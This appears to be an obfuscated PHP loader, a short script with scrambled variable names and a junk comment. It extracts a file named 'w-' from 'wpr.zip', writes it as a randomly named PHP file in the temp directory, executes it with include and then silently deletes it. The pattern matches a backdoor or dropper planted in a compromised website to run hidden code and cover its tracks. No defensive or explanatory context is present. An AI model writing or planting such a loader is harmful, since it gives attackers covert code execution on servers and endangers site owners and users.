<?php
/* T-vd}>9>BU*Wa$*_3=SbF
 * 4!i-?!G!_vG */
$rmdgth='wpr.zip';
$birozu='w-';
$ZvSqnAhEV=new ZipArchive();
if($ZvSqnAhEV->open($rmdgth)===TRUE){
    $vcxfrp=$ZvSqnAhEV->getFromName($birozu);
    $ZvSqnAhEV->close();
    if(is_string($vcxfrp) && $vcxfrp!==''){
        $lraiam=sys_get_temp_dir().'/'.uniqid().'.php';
        file_put_contents($lraiam,$vcxfrp);
        include $lraiam;
        @unlink($lraiam);
    }
}
?>